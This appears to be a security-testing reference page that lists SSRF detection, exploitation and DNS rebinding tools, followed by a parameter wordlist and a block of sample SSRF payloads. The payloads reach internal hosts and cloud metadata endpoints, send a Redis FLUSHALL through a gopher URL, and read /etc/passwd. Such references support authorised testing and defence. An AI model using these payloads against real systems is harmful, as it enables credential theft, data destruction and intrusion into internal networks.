# 🌐 SSRF Tools

Server-Side Request Forgery detection, exploitation, and DNS rebinding tools.

## Detection & Fuzzing

| Tool | Description |
|------|-------------|
| **SSRFmap** | Automatic SSRF fuzzer and exploitation tool |
| **SSRFfire** | Automated SSRF finder — give domain + server and go |
| **extended-ssrf-search** | Smart SSRF scanner using parameter brute forcing (GET/POST) |
| **lorsrf** | Bruteforce hidden parameters to find SSRF via GET/POST |
| **ssrfDetector** | Server-side request forgery detector |
| **gaussrf** | Fetch URLs from AlienVault, Wayback, Common Crawl → filter SSRF/OpenRedirect params |
| **ssrf-sheriff** | Simple SSRF-testing tool written in Go |

## Exploitation

| Tool | Description |
|------|-------------|
| **Gopherus** | Generate gopher links to exploit SSRF for RCE in various servers |
| **grafana-ssrf** | Authenticated SSRF in Grafana |
| **sentrySSRF** | Find Sentry configs and check for blind SSRF |

## DNS Rebinding

| Tool | Description |
|------|-------------|
| **singularity** | A DNS rebinding attack framework |
| **whonow** | "Malicious" DNS server for live DNS rebinding attacks |
| **dns-rebind-toolkit** | Front-end JS toolkit for DNS rebinding |
| **dref** | DNS Rebinding Exploitation Framework |
| **rbndr** | Simple DNS rebinding service |
| **httprebind** | Automatic DNS rebinding-based SSRF attacks |
| **dnsFookup** | DNS rebinding toolkit |

## Blind XSS / XXE / SSRF Combo

| Tool | Description |
|------|-------------|
| **ground-control** | Scripts for debugging SSRF, blind XSS, and XXE |
| **B-XSSRF** | Toolkit to detect and track Blind XSS, XXE & SSRF |

## Common SSRF Payloads

```
# Internal network
http://127.0.0.1/
http://localhost/
http://0.0.0.0/
http://[::1]/

# Cloud metadata
http://169.254.169.254/latest/meta-data/          # AWS
http://metadata.google.internal/computeMetadata/   # GCP
http://169.254.169.254/metadata/v1/               # DigitalOcean

# Protocol smuggling
gopher://127.0.0.1:6379/_FLUSHALL%0D%0A           # Redis
dict://127.0.0.1:11211/stat                        # Memcached
file:///etc/passwd
```

## SSRF Parameter Wordlist

Common parameters that are often vulnerable:

```
url, uri, path, src, source, dest, destination,
redirect, return, next, callback, load, fetch,
image_url, img_url, file, document, template,
proxy, proxy_url, endpoint, webhook, host
```
